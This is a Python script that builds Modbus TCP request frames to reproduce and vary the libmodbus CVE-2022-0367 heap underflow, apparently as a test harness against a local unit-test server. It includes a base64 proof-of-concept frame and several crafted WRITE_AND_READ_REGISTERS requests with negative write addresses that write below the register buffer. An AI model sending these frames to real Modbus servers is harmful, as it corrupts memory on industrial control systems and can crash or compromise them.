#!/usr/bin/env python3
"""Generate Modbus TCP request frames that probe the modbus_reply() bounds
check of libmodbus.cve-2022-0367.

Usage: python3 warr_make_cases.py OUTDIR

OUTDIR receives one <case>.bin per case (the raw bytes of one Modbus TCP
request) and a manifest.tsv with the columns case, file, note.  The frames
are sent, one per server invocation, to tests/unit-test-server by
scripts/warr_run_variant.sh.

The server maps holding registers at start_registers = UT_REGISTERS_ADDRESS
= 0x160 (352) with nb_registers = UT_REGISTERS_NB_MAX = 0x20 (32), so valid
register addresses are 352..383 and tab_registers is a 64-byte heap buffer.
The reported defect is in the MODBUS_FC_WRITE_AND_READ_REGISTERS branch,
whose address check tests `mapping_address < 0` twice instead of testing
`mapping_address_write < 0`, so a write address below start_registers
(mapping_address_write < 0) that is not also caught by the write upper-bound
check reaches the write loop and writes tab_registers below the buffer.

Case families (addresses are absolute Modbus addresses):
  poc            the dataset PoC frame
  wneg           WARR, write address < start, nb_write small so the write
                 upper-bound check does not catch it (the missing check)
  wmask          WARR, write address < start but nb_write large enough that
                 (mapping_address_write + nb_write) > nb_registers, so the
                 existing write upper-bound check catches it on the base too
  wover          WARR, write address valid but write range past the end
  wok            WARR, valid write and read (including the max boundary)
  rneg           WARR, read address < start (the read lower check is present)
  rover          WARR, read address valid but read range past the end
  wmr_neg/ok     WRITE_MULTIPLE_REGISTERS, a sibling branch
  mask_neg       MASK_WRITE_REGISTER, a sibling branch
"""
import struct
import sys
from pathlib import Path

START = 0x160  # UT_REGISTERS_ADDRESS
NB = 0x20      # UT_REGISTERS_NB_MAX (32 registers)
UNIT = 0xFF
TID = 0x0001

FC_WRITE_AND_READ = 0x17
FC_WRITE_MULTIPLE = 0x10
FC_MASK_WRITE = 0x16


def mbap(pdu):
    length = 1 + len(pdu)  # unit id + pdu
    return struct.pack(">HHHB", TID, 0, length, UNIT) + pdu


def warr(read_addr, read_nb, write_addr, write_nb, bytecount=None, data=None):
    if bytecount is None:
        bytecount = write_nb * 2
    if data is None:
        data = bytes([0x12, 0x34] * write_nb)
    pdu = struct.pack(">BHHHHB", FC_WRITE_AND_READ, read_addr, read_nb,
                      write_addr, write_nb, bytecount) + data
    return mbap(pdu)


def wmr(addr, nb, bytecount=None, data=None):
    if bytecount is None:
        bytecount = nb * 2
    if data is None:
        data = bytes([0x00, 0x01] * nb)
    pdu = struct.pack(">BHHB", FC_WRITE_MULTIPLE, addr, nb, bytecount) + data
    return mbap(pdu)


def mask(addr, and_mask=0x00FF, or_mask=0x0000):
    pdu = struct.pack(">BHHH", FC_MASK_WRITE, addr, and_mask, or_mask)
    return mbap(pdu)


def poc_frame():
    import base64
    return base64.b64decode("A90AAAAN/xcBYgABAIQAAQLXEQ==")


def build():
    cases = []
    # dataset PoC: read 0x162 nb1, write 0x84 (132) nb1 -> mapping_address_write = -220
    cases.append(("poc", poc_frame(),
                  "dataset PoC: read 0x162 nb1 write 0x84 nb1 ma_write=-220"))

    # wneg: negative write address, small nb_write (upper check does not catch)
    for addr, ma in [(0x15F, -1), (0x158, -8), (0x100, -96), (0x000, -352)]:
        cases.append((f"wneg_a{addr:04x}", warr(0x160, 1, addr, 1),
                      f"write addr 0x{addr:x} ma_write={ma} nb_write=1"))
    # a negative start whose range ends back inside the buffer (upper check passes)
    cases.append(("wneg_wrap", warr(0x160, 1, 0x100, 100),
                  "write addr 0x100 ma_write=-96 nb_write=100 end=4<=32"))

    # wmask: small-negative write address with nb_write large enough that
    # (mapping_address_write + nb_write) > nb_registers, so the existing write
    # upper-bound check catches it on the base too
    cases.append(("wmask_a015f", warr(0x160, 1, 0x15F, 40),
                  "write addr 0x15f ma_write=-1 nb_write=40 end=39>32"))
    cases.append(("wmask_a015b", warr(0x160, 1, 0x15B, 120),
                  "write addr 0x15b ma_write=-5 nb_write=120 end=115>32"))

    # wover: write address valid, range past the end
    cases.append(("wover_a017e", warr(0x160, 1, 0x17E, 5),
                  "write addr 0x17e ma_write=30 nb_write=5 end=35>32"))

    # wok: valid WARR
    cases.append(("wok_client", warr(0x161, 2, 0x160, 3),
                  "valid: read ma=1 nb=2, write ma_write=0 nb_write=3"))
    cases.append(("wok_full", warr(0x160, 1, 0x160, 32),
                  "valid max: write ma_write=0 nb_write=32 fills buffer"))

    # rneg: read address negative (read lower check present on both)
    cases.append(("rneg_a0100", warr(0x100, 1, 0x160, 1),
                  "read addr 0x100 ma=-96, write valid"))
    # rover: read range past the end (read upper check present on both)
    cases.append(("rover_a017e", warr(0x17E, 5, 0x160, 1),
                  "read addr 0x17e ma=30 nb=5 end=35>32, write valid"))

    # sibling WRITE_MULTIPLE_REGISTERS
    cases.append(("wmr_neg_a0100", wmr(0x100, 3),
                  "WRITE_MULTIPLE ma=-96 (sibling, check present)"))
    cases.append(("wmr_ok_a0160", wmr(0x160, 3),
                  "WRITE_MULTIPLE valid ma=0 nb=3"))
    # sibling MASK_WRITE_REGISTER
    cases.append(("mask_neg_a0100", mask(0x100),
                  "MASK_WRITE ma=-96 (sibling, check present)"))
    cases.append(("mask_ok_a0160", mask(0x160),
                  "MASK_WRITE valid ma=0"))
    return cases


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    manifest = ["case\tfile\tnote"]
    for name, frame, note in build():
        (outdir / f"{name}.bin").write_bytes(frame)
        manifest.append(f"{name}\t{name}.bin\t{note}")
    (outdir / "manifest.tsv").write_text("\n".join(manifest) + "\n")
    print(f"wrote {len(manifest)-1} cases to {outdir}")


if __name__ == "__main__":
    main()
